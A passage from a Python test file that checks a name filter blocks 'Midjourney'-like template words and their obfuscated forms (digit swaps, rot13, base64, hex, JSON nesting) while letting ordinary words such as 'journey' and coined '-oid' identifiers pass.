            "al", "ax", "blorp", "ell", "vel", "zor",
            "quin", "qu", "x", "q", "ska", "tre",
        )
        for chunk in (
            "quasar", "via", "violet", "ell", "ella",
            "orb", "una", "elm", "lax", "end",
        )
    ]
    _r17_must += [
        f"{chunk}{piece}oid"
        for piece in ("blorp", "vel", "zor", "ell", "una")
        for chunk in ("ell", "orb", "una", "elm")
    ]
    # Multisuffix stacking does not reset.
    _r17_must += [
        f"{stem}idoid"
        for stem in (
            "blorp", "zorbl", "quint", "tess", "berx",
            "test", "admin",
        )
    ]
    # Combining paradigm incl. syn assimilation and
    # vowel-final roots, tech incl. generated js
    # bases and prefixed forms, bound blood bases.
    _r17_must += [
        f"{root}{tail}"
        for root in (
            "sym", "symo", "syma", "syl", "sys", "syn",
            "iso", "isoo", "isoa", "oo", "ooo", "ooa",
            "zo", "zoo", "zoa",
        )
        for tail in ("oid", "aid")
    ]
    _r17_must += [
        f"{root}{tail}"
        for root in (
            "vulkan", "opengl", "webgpu", "cli", "lyft",
            "nuxt", "next", "pixi",
        )
        for tail in ("oid", "aid")
    ]
    _r17_must += [
        f"{prefix}{root}oid"
        for prefix in ("j", "vel", "blorp")
        for root in (
            "cli", "lyft", "nuxt", "vulkan", "quasar",
            "d3js", "oauth", "etcd",
        )
    ]
    _r17_must += [
        f"{root}{suffix}oid"
        for root in ("staem", "haem", "aem")
        for suffix in ("", "ia", "ism", "ity")
    ]
    assert not [
        word for word in dict.fromkeys(_r17_must)
        if word not in _ID_LEXICON
        and _ordinary_id_word(word)
    ], "r17 must-block escapes"
    # Bare target-derived stem + journey, glued and
    # spaced, and digit-folded journey in every view.
    for _stem in sorted(_TARGET_DERIVED):
        if _stem in ("mid", "journey"):
            continue
        for _phrase in (
            f"{_stem} journey", f"{_stem}journey",
        ):
            expect_blocked(
                f"r17-target:{_phrase}",
                lambda ph=_phrase: _assert_no_mj_template(
                    "image.json", ph.encode()
                ),
            )
    for _raw in (
        b"j0urney", b"J0URNEY", b"j0urneys",
        codecs.decode("j0urney", "rot13").encode(),
        base64.b64encode(b"j0urney"),
        b"j0urney".hex().encode(),
        json.dumps({"x": "j0urney"}).encode(),
        json.dumps({"a": {"b": "j0urney"}}).encode(),
        b"[j0urney]",
    ):
        expect_blocked(
            f"r17-digit:{_raw[:16]!r}",
            lambda r=_raw: _assert_no_mj_template(
                "image.json", r
            ),
        )
    expect_blocked(
        "r17-digit-file",
        lambda: _assert_no_mj_template(
            "j0urney.json", b"{}"
        ),
    )
    assert not failures, f"r17 mutations not blocked: {failures}"
    # Coinage legal side: chunk-free nonce roots and
    # root+remainder crossing forms pass by
    # no-segmentation alone, whatever their shape.
    _r17_legal = (
        "boln", "bulm", "elna", "erla", "gukl", "irna",
        "kilna", "korza", "lers", "meid", "mubr",
        "opra", "pebl", "pirna", "berxar", "berxell",
        "blaelxell", "blorpaklell", "clakaor",
        "beikrar", "beirfell", "birnell", "blalbell",
        "quintar", "tessell", "bialkell", "cliapar",
    )
    assert all(
        _ordinary_id_word(f"{stem}{tail}")
        for stem in _r17_legal
        for tail in ("oid", "aid")
        if f"{stem}{tail}" not in _ID_LEXICON
        and f"{stem}{tail}" != "bulmaid"
    ), "r17 coinage false-blocks"
    for legal_text in (
        "journey", "mid journey", "valid journey",
        "acid journey", "the journey", "journeyman",
    ):
        _assert_no_mj_template(
            "image-gen.json", legal_text.encode(),
            legal_text,
        )
